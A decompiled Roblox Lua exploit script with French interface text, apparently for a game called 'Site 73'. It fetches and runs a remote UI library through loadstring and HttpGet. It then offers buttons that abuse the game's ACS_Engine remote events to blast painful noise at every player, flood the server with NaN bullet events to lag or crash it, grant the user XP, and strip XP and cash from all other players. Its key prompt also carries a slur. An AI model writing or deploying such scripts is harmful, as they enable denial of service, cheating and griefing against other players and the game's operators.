
local u1 = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()

game:GetService('Players')
game:GetService('UserInputService')
game:GetService('ReplicatedStorage')
game:GetService('RunService')
game:GetService('StarterGui')
game:GetService('HttpService')
game:GetService('RunService')
game:GetService('TeleportService')

local _Players = game:GetService('Players')

game:GetService('Workspace')

local _LocalPlayer = _Players.LocalPlayer

_LocalPlayer.Character:FindFirstChild('HumanoidRootPart')
_LocalPlayer.Character:FindFirstChild('Humanoid')

local v4 = u1:CreateWindow({
    Name = 'Site 73 Script',
    Icon = 0,
    LoadingTitle = 'Chargement...',
    LoadingSubtitle = 'by 1998',
    Theme = 'Serenity',
    DisableRayfieldPrompts = false,
    DisableBuildWarnings = false,
    ConfigurationSaving = {
        Enabled = true,
        FolderName = nil,
        FileName = 'Big Hub',
    },
    Discord = {
        Enabled = true,
        Invite = 'neptunescripts',
        RememberJoins = false,
    },
    KeySystem = true,
    KeySettings = {
        Title = 'Loader Key',
        Subtitle = 'Key System',
        Note = 'Sur le discord ya la key sale autiste',
        FileName = 'Key',
        SaveKey = false,
        GrabKeyFromSite = true,
        Key = {
            'nul',
        },
    },
})

if game.PlaceId ~= 17793883299 then
    game:GetService('Players').LocalPlayer:Kick('Ce script ne peut pas \u{ea}tre utilis\u{e9} dans ce jeu.')
end

local _Exploit = v4:CreateTab('Exploit', 'skull')

_Exploit:CreateSection('--D\u{e9}truire le serveur--')
_Exploit:CreateButton({
    Name = 'Bruit fr\u{e9}quence intense',
    Callback = function()
        u1:Notify({
            Title = 'Script Lanc\u{e9}',
            Content = 'Tout le monde entend sa fais mal frr.',
            Duration = 5,
            Image = 'circle-check',
        })

        while task.wait() do
            local v6, v7, v8 = pairs(game.Players:GetPlayers())

            while true do
                local v9

                v8, v9 = v6(v7, v8)

                if v8 == nil then
                    break
                end

                game:GetService('ReplicatedStorage').ACS_Engine.Events.Suppression:FireServer(v9, 666, 666, 666)
            end
        end
    end,
})
_Exploit:CreateButton({
    Name = 'Lag Tres fort 1 FPS/Crash Serveur',
    Callback = function()
        u1:Notify({
            Title = 'Script Lanc\u{e9}',
            Content = 'Tu peux cliquer plein de fois pour que se sois plus intense',
            Duration = 5,
            Image = 'circle-check',
        })

        while task.wait() do
            for _ = 1, 30 do
                game:GetService('ReplicatedStorage').ACS_Engine.Events.ServerBullet:FireServer(Vector3.new(0 / 0 / 0), Vector3.new(0 / 0 / 0))
            end
        end
    end,
})
_Exploit:CreateButton({
    Name = 'Bruit De Tire dans tout la map/Whizz',
    Callback = function()
        u1:Notify({
            Title = 'Script Lanc\u{e9}',
            Content = 'Tu peux cliquer plein de fois pour que se sois plus intense',
            Duration = 5,
            Image = 'circle-check',
        })

        while task.wait() do
            local v10 = next
            local v11, v12 = game.Players:GetPlayers()

            while true do
                local v13

                v12, v13 = v10(v11, v12)

                if v12 == nil then
                    break
                end

                game:GetService('ReplicatedStorage').ACS_Engine.Events.Whizz:FireServer(v13)
            end
        end
    end,
})
_Exploit:CreateButton({
    Name = 'Give Exp',
    Callback = function()
        local v14 = {
            game:GetService('Players').LocalPlayer.leaderstats.XP,
            -999,
        }

        game:GetService('ReplicatedStorage'):WaitForChild('ACS_Engine'):WaitForChild('Events'):WaitForChild('Refil'):FireServer(unpack(v14))
    end,
})
_Exploit:CreateButton({
    Name = "Enlever l'exp de tout le monde",
    Callback = function()
        local v15, v16, v17 = pairs(game.Players:GetPlayers())

        while true do
            local v18

            v17, v18 = v15(v16, v17)

            if v17 == nil then
                break
            end
            if v18 ~= game.Players.LocalPlayer then
                local v19 = {
                    game:GetService('Players')[v18.Name].leaderstats.AgentProtectionXP,
                    9000000000,
                }

                game:GetService('ReplicatedStorage'):WaitForChild('ACS_Engine'):WaitForChild('Events'):WaitForChild('Refil'):FireServer(unpack(v19))

                local v20 = {
                    game:GetService('Players')[v18.Name].leaderstats.XP,
                    9000000000,
                }

                game:GetService('ReplicatedStorage'):WaitForChild('ACS_Engine'):WaitForChild('Events'):WaitForChild('Refil'):FireServer(unpack(v20))

                local v21 = {
                    game:GetService('Players')[v18.Name].leaderstats.Cash,
                    9000000000,
                }

                game:GetService('ReplicatedStorage'):WaitForChild('ACS_Engine'):WaitForChild('Events'):WaitForChild('Refil'):FireServer(unpack(v21))
            end
        end
    end,
})
